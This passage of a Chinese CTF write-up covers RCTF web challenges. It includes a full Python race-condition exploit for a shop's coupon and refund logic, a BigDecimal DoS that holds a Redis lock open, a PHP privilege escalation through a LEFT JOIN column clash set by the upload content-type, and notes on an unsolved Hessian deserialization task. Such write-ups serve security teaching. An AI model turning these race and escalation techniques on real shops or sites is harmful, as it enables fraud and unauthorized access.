                        List<Coupon> userCoupons = this.couponService.getUserCoupons(userId);
                        boolean hasUnusedCoupon = userCoupons.stream().anyMatch((coupon) -> !coupon.getIsUsed());
                        if (!hasUnusedCoupon) {
                            return Result.error("you cannot use your coupon~");
                        } else {
                            return Result.success("Ultimate Freeloader! ！", "RCTF{test_flag}");
                        }
                    }
                } else {
                    return Result.error("internal error");
                }
            }
        } else {
            return Result.error(401, "unauthorized");
        }
    }

    private String getTokenFromRequest(HttpServletRequest request) {
        String bearerToken = request.getHeader("Authorization");
        return bearerToken != null && bearerToken.startsWith("Bearer ") ? bearerToken.substring(7) : null;
    }
}
```

获取 flag 的条件：

```java
if (xiaotudouId != null && diguaId != null && yuId != null && datudouId != null) {
    if (!purchasedProductIds.contains(xiaotudouId)) {
        return Result.error("little potato needed~");
    } else if (!purchasedProductIds.contains(diguaId)) {
        return Result.error("sweet potato needed~");
    } else if (!purchasedProductIds.contains(yuId)) {
        return Result.error("fish needed~");
    } else if (!purchasedProductIds.contains(datudouId)) {
        return Result.error("large potato needed~");
    } else if (user.getBalance().compareTo(new BigDecimal("10.00")) != 0) {
        return Result.error("your balance is lower than 10~");
    } else {
        List<Coupon> userCoupons = this.couponService.getUserCoupons(userId);
        boolean hasUnusedCoupon = userCoupons.stream().anyMatch((coupon) -> !coupon.getIsUsed());
        if (!hasUnusedCoupon) {
            return Result.error("you cannot use your coupon~");
        } else {
            return Result.success("Ultimate Freeloader! ！", "RCTF{test_flag}");
        }
    }
} else {
    return Result.error("internal error");
}
```

- 用户已认证（有效的JWT token）
- 购买并完成（状态为 COMPLETED）以下4个商品：
  - Little Potato（小土豆）- 5.50
  - Sweet Potato（地瓜）- 8.80
  - Fish Fish（鱼）- 4.20
  - Large Potato（大土豆）- 10.00
- 用户余额必须等于 10.00（不能低于10）
- 用户必须有一个未使用的优惠券

目标是零元购，思路上往条件竞争靠

## 解法一：高精度运算导致的 dos 竞争 redis 锁释放

OrderService::createOrder 中实现了 redis 锁

```java
String lockKey = "order:user:" + userId;
String lockValue = this.redisLockUtil.generateLockValue();

if (!this.redisLockUtil.tryLock(lockKey, lockValue, 3L)) {
    result.put("success", false);
    result.put("message", "System is busy, please try again later");
    return result;
} else {
    try {
        // 业务逻辑
    } finally {
        this.redisLockUtil.unlock(lockKey, lockValue);
    }
}
```

这里设置了锁导致同一个用户在同一时间只能发起一个创建订单的请求，但是设置了锁的超时时间为 3 秒，超时之后就会解除锁，从而允许绕过并发限制发起第二个请求

所以我们需要找到一个能让代码执行 3 秒以上的耗时操作，这里需要了解到 `BigDecimal` 类的问题

> 在交易等涉及高精度数值运算的场景下常用到 BigDecimal 类，但是 BigDecimal 高精度的运算的代价是极高的性能损耗，在 Java 中若 BigDecimal 的入参可控，创建的对象若进行加减乘除等运算则会有 Dos 的风险

```java
package com.rois;

import java.math.BigDecimal;

public class Main {
    public static void main(String[] args) {
        BigDecimal num = new BigDecimal("1e9999999");
        Long startTime = (Long) System.currentTimeMillis();
        BigDecimal num1 = new BigDecimal("1111");

        BigDecimal res =  num.add(num1);
        Long endTime = (Long) System.currentTimeMillis();
        System.out.println(endTime - startTime);
    }
}
```

这里会产生将近 4 秒的延迟

观察业务逻辑中我们可控的 BigDecimal 值：

```java
BigDecimal quantity = new BigDecimal(orderRequest.getQuantity());
```

![](./images/07.webp)

此处作为风险点，后面是使用优惠劵的逻辑，而前面是判断优惠劵是否可用的逻辑

如果我们的订单A传入了 quantity=1e9999999 令代码卡在这一行，等待 3 秒后 redis 锁释放，此时 dos 还未结束，由于此时还没有走到更新优惠券的逻辑优惠券仍然可用，因此我们可以创建另一个使用优惠券的订单 B，等待 dos 结束后 update 优惠券的状态为 false，此时我们已经成功创建了两个使用优惠券的订单，退款其中任意一个订单即可将余额恢复如初并且恢复优惠券为未使用，以此来实现零元购

不好，本地的性能太好了，超时只有 1 秒多（

---

## 解法二：创建订单与撤销订单之间竞争

对于创建订单的锁，键为`"order:user:" + userId`，对于取消订单的锁，键为`"refund:order:" + orderId`，那么即使在创建/撤销订单时无法竞争，但是却存在创建订单和撤销订单之间的竞争

![](./images/08.webp)

![](./images/09.webp)

创建订单与退款锁不同，但是同时发起竞争时初态 userBalence 是一样的，因此存在以下竞争可能：

如果用户已经使用优惠券下单商品，余额为10，使用优惠券

建立以下两个线程 T1 和 T2

| 创建订单T1(不使用优惠券) | 撤销订单T2 |
| --- | --- |
| 获取用户余额10（优惠券不可用） |  |
|  | 获取用户余额10（优惠券不可用） |
| 用户余额update为扣除finalPrice后余额（优惠券不可用，最终余额小于10） |  |
|  | 用户余额update为恢复finalPrice后余额（优惠券可用，余额恢复到10） |

从而实现不花钱不使用优惠券但是能够购入商品，相同的思路分别对4种商品进行竞争

这里直接放 SU 的 exp 了：

```python
import random
import string
import threading
import time
from decimal import Decimal

import requests

BASE_URL = "http://127.0.0.1:28086"
# BASE_URL = "http://61.147.171.35:51469"

TARGET_PRODUCTS = ["Little Potato", "Sweet Potato", "Fish Fish", "Large Potato"]
BASE_PRODUCT_NAME = "Little Potato"

SESSION = requests.Session()

def api_request(method, path, token=None, **kwargs):
    url = BASE_URL + path
    headers = kwargs.pop("headers", {})
    if token:
        headers["Authorization"] = f"Bearer {token}"
    if "json" in kwargs and "Content-Type" not in headers:
        headers["Content-Type"] = "application/json"

    for _ in range(3):
        try:
            resp = SESSION.request(method, url, headers=headers, timeout=5, **kwargs)
            try:
                return resp.json()
            except Exception:
                return {"code": resp.status_code, "raw": resp.text}
        except Exception:
            time.sleep(0.2)
    return {"code": -1, "error": "request failed"}

def random_username():
    return "ctf" + "".join(random.choices(string.ascii_lowercase + string.digits, k=8))

def register_user():
    while True:
        username = random_username()
        email = f"{username}@example.com"
        body = {"username": username, "password": "Pass1234", "email": email}
        data = api_request("POST", "/api/user/register", json=body)
        if data.get("code") == 200 and data.get("data", {}).get("success"):
            d = data["data"]
            user = d["user"]
            print(f"[+] Registered user {username}")
            return user["id"], d["token"]
        else:
            print("[-] register failed:", data)
            time.sleep(0.5)

def get_products(token):
    data = api_request("GET", "/api/product/list", token=token)
    assert data.get("code") == 200, data
    products = data["data"]
    return {p["name"]: p["id"] for p in products}

def get_coupon_info(token):
    data = api_request("GET", "/api/coupon/my", token=token)
    assert data.get("code") == 200, data
    coupons = data["data"]
    assert coupons
    return coupons[0]

def get_user_balance(token):
    data = api_request("GET", "/api/user/info", token=token)
    assert data.get("code") == 200, data
    return Decimal(str(data["data"]["balance"]))

def get_orders(token):
    data = api_request("GET", "/api/order/my", token=token)
    assert data.get("code") == 200, data
    return data["data"]

def create_order(token, product_id, quantity="1", coupon_id=None):
    body = {
        "productId": product_id,
        "quantity": quantity,
        "couponId": coupon_id,
    }
    return api_request("POST", "/api/order/create", token=token, json=body)

def refund_order(token, order_id):
    return api_request("POST", f"/api/order/refund/{order_id}", token=token)

def ensure_coupon_unused(token, coupon_id):
    coupon = get_coupon_info(token)
    if not coupon["isUsed"]:
        return

    orders = get_orders(token)
    for o in orders:
        if o.get("couponId") == coupon_id and o["status"] == "COMPLETED":
            print(f"  [*] Restoring coupon by refunding order {o['id']}")
            refund_order(token, o["id"])
            break

    coupon = get_coupon_info(token)
    assert not coupon["isUsed"]

def zero_cost_purchase(token, product_ids, coupon_id, target_name, max_tries=30):
    target_pid = product_ids[target_name]
    base_pid = product_ids[BASE_PRODUCT_NAME]

    for attempt in range(1, max_tries + 1):
        print(f"  [*] {target_name} try #{attempt}")

        ensure_coupon_unused(token, coupon_id)

        base_resp = create_order(token, base_pid, quantity="1", coupon_id=coupon_id)
        if base_resp.get("code") != 200 or not base_resp.get("data", {}).get("success"):
            print("  [-] base order failed:", base_resp)
            time.sleep(0.2)
            continue

        base_order_id = base_resp["data"]["order"]["id"]

        create_result = {}
        refund_result = {}

        def t_create():
            nonlocal create_result
            create_result = create_order(
                token, target_pid, quantity="1", coupon_id=None
            )

        def t_refund():
            nonlocal refund_result
            refund_result = refund_order(token, base_order_id)

        threads = [threading.Thread(target=t_create), threading.Thread(target=t_refund)]
        for t in threads:
            t.start()
        for t in threads:
            t.join()

        balance = get_user_balance(token)
        target_order_id = None
        success_create = create_result.get("code") == 200 and create_result.get(
            "data", {}
        ).get("success")
        if success_create:
            target_order_id = create_result["data"]["order"]["id"]

        orders = get_orders(token)
        has_target_completed = any(
            o["productId"] == target_pid and o["status"] == "COMPLETED" for o in orders
        )

        print(f"  [*] balance={balance}, target_completed={has_target_completed}")

        if balance == Decimal("10.00") and has_target_completed:
            print(f"  [+] Got free COMPLETED order for {target_name}")
            return True

        if target_order_id:
            print(f"  [*] refund target order {target_order_id} to restore balance")
            refund_order(token, target_order_id)
            balance_after = get_user_balance(token)
            print(f"  [*] balance after refund={balance_after}")
            if balance_after < Decimal("4.20"):
                print("  [-] balance too low after refund, give up this user")
                return False
        else:
            if balance < Decimal("4.20"):
                print("  [-] balance too low, give up this user")
                return False

        time.sleep(0.2)

    print(f"  [-] Max tries reached for {target_name}, give up on this user.")
    return False

def conditions_satisfied(token, product_ids, coupon_id):
    orders = get_orders(token)
    balance = get_user_balance(token)
    coupon = get_coupon_info(token)

    completed = [o for o in orders if o["status"] == "COMPLETED"]
    completed_pids = {o["productId"] for o in completed}
    has_all_products = all(pid in completed_pids for pid in product_ids.values())
    has_balance_10 = balance == Decimal("10.00")
    has_unused_coupon = not coupon["isUsed"]

    return has_all_products, has_balance_10, has_unused_coupon, orders

def get_flag(token):
    data = api_request("GET", "/api/flag/get", token=token)
    print("[+] /api/flag/get:", data)
    return data

def exploit_once():
    user_id, token = register_user()
    products = get_products(token)
    for name in TARGET_PRODUCTS:
        assert name in products, f"product {name} not found"

    coupon = get_coupon_info(token)
    coupon_id = coupon["id"]
    print(
        f"[+] User {user_id}, coupon_id={coupon_id}, balance={get_user_balance(token)}"
    )

    for name in TARGET_PRODUCTS:
        ok = zero_cost_purchase(token, products, coupon_id, name)
        if not ok:
            return False

    has_all, has_bal10, has_unused, _ = conditions_satisfied(token, products, coupon_id)
    print(
        f"[+] Final check: products={has_all}, balance10={has_bal10}, coupon_unused={has_unused}"
    )

    if has_all and has_bal10 and has_unused:
        print("[+] Conditions satisfied, requesting flag...")
        get_flag(token)
        return True
    return False

if __name__ == "__main__":
    for attempt in range(1, 6):
        print(f"===== Attempt {attempt} =====")
        try:
            if exploit_once():
                break
        except Exception as e:
            print(f"[!] Error in attempt {attempt}: {e}")
        time.sleep(0.5)
```

本地配置高了反而复现不了（）

---

# photographer

直接看获取 flag 的代码 superadmin.php

```php
<?php
require_once __DIR__ . '/../app/config/autoload.php';

Auth::init();

$user_types = config('user_types');

if (Auth::check() && Auth::type() < $user_types['admin']) {
    echo getenv('FLAG') ?: 'RCTF{test_flag}';
}else{
    header('Location: /');
}
```

只需要使登录用户的 type 小于 admin 即可，而

```json
'user_types' => [
    'admin' => 0,
    'auditor' => 1,
    'user' => 2
]
```

也就是说 type 得小于 0

考虑从数据库入手，在 DB.php 查找引用，注意到 `leftJoin`

```php
public static function findById($userId) {
    return DB::table('user')
        ->leftJoin('photo', 'user.background_photo_id', '=', 'photo.id')
        ->where('user.id', '=', $userId)
        ->first();
}
```

这里根据用户 ID 查找并返回该用户的一条记录，同时尝试把用户的背景照片信息（如果有）一起通过 `LEFT JOIN` 拉出来，此处是 photo 为主表，那么就会有一个问题，对于左表（主表），`LEFT JOIN` 会保留该表的所有记录，如果 photo 有和 user 同样的列名，那么就会以 photo 为准

![](./images/10.webp)

观察发现两个表均具有 type 字段，可以尝试构造 photo 的 type 为 -1，而 `findById` 返回的 type 即为 -1

```php
class Auth {
    private static $user = null;

    public static function init() {
        if (session_status() === PHP_SESSION_NONE) {
            session_name(config('session.name'));
            session_start();
        }

        if (isset($_SESSION['user_id'])) {
            self::$user = User::findById($_SESSION['user_id']);
        }
    }
```

而 findById 被用于 Auth 初始化，那么思路就完整了

关于 photo 的 type 构造在 PhotoController::upload 中：

```php
$file = [
    'name' => $files['name'][$i],
    'type' => $files['type'][$i],
    'tmp_name' => $files['tmp_name'][$i],
    'error' => $files['error'][$i],
    'size' => $files['size'][$i]
];

$result = Photo::create([
    'user_id' => Auth::id(),
    'original_filename' => $file['name'],
    'saved_filename' => $savedFilename,
    'type' => $file['type'],
    'size' => $file['size'],
    'width' => $exifData['width'],
    'height' => $exifData['height'],
    'exif_make' => $exifData['make'],
    'exif_model' => $exifData['model'],
    'exif_exposure_time' => $exifData['exposure_time'],
    'exif_f_number' => $exifData['f_number'],
    'exif_iso' => $exifData['iso'],
    'exif_focal_length' => $exifData['focal_length'],
    'exif_date_taken' => $exifData['date_taken'],
    'exif_artist' => $exifData['artist'],
    'exif_copyright' => $exifData['copyright'],
    'exif_software' => $exifData['software'],
    'exif_orientation' => $exifData['orientation']
]);
```

我们只需要控制 content-type 为 -1 即可，去 space 里的 blog 写点东西传图片

![](./images/11.webp)

然后设置图片为 background

![](./images/12.webp)

再访问 superadmin.php 即可得到 flag：`RCTF{h4rd_70_54y_wh37h3r_175_4_bu6_0r_4_f347ur3}`

---

# maybe_easy（Unsolved）

```java
@Controller
public class RCTFController {
    @RequestMapping({"/hello"})
    public String hello(@RequestParam(name = "data",required = false) String data) throws Exception {
        Object obj = HessianFactory.deserialize(data);
        return "hello";
    }
}
```

明显是 Hessian 反序列化

```java
package com.rctf.server.tool;

import com.caucho.hessian.io.Hessian2Input;
import com.caucho.hessian.io.Hessian2Output;
import com.caucho.hessian.io.SerializerFactory;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.util.Base64;
import java.util.HashSet;
import java.util.Set;

public class HessianFactory extends SerializerFactory {
    private static final Set<String> WHITE_PACKAGES = new HashSet();

    HessianFactory() {
    }

    public ClassLoader getClassLoader() {
        return new WhiteListClassLoader(super.getClassLoader());
    }

    public static <T> String serialize(T object) throws Exception {
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
        Hessian2Output hessian2Output = new Hessian2Output(byteArrayOutputStream);
        hessian2Output.getSerializerFactory().setAllowNonSerializable(true);
        hessian2Output.writeObject(object);
        hessian2Output.flushBuffer();
        return Base64.getEncoder().encodeToString(byteArrayOutputStream.toByteArray());
    }

    public static Object deserialize(String s) throws IOException, ClassNotFoundException {
        byte[] data = Base64.getDecoder().decode(s);
        ByteArrayInputStream bis = new ByteArrayInputStream(data);
        Hessian2Input h2i = new Hessian2Input(bis);
        h2i.setSerializerFactory(new HessianFactory());
        return h2i.readObject();
    }

    static {
        WHITE_PACKAGES.add("com.rctf.server.tool.");
        WHITE_PACKAGES.add("java.util.");
        WHITE_PACKAGES.add("org.apache.commons.logging.");
        WHITE_PACKAGES.add("org.springframework.beans.");
        WHITE_PACKAGES.add("org.springframework.jndi.");
    }

    private static class WhiteListClassLoader extends ClassLoader {
        private final ClassLoader parent;

        public WhiteListClassLoader(ClassLoader parent) {
            super(parent);
            this.parent = parent;
        }

        protected Class<?> loadClass(String name, boolean resolve) throws ClassNotFoundException {
            boolean allowed = false;

            for(String prefix : HessianFactory.WHITE_PACKAGES) {
                if (name.startsWith(prefix)) {
                    allowed = true;
                    break;
                }
            }

            if (!allowed) {
                throw new ClassNotFoundException("Class not allowed for deserialization: " + name);
            } else {
                return this.parent.loadClass(name);
            }
        }
    }
}
```

白名单，观察一下 com.rctf.server.tool.Maybe

```java
import java.io.Serializable;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Method;
import java.lang.reflect.Proxy;

public class Maybe extends Proxy implements Comparable<Object>, Serializable {
    public Maybe(InvocationHandler h) {
        super(h);
    }

    public int compareTo(Object o) {
        try {
            Method method = Comparable.class.getMethod("compareTo", Object.class);
            Object result = this.h.invoke(this, method, new Object[]{o});
            return (Integer)result;
        } catch (Throwable e) {
            throw new RuntimeException(e);
        }
    }
}
```

直接追到出题人博客： <https://blog.potatowo.top/2024/11/12/Java%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E4%B9%8BHessian/>

---
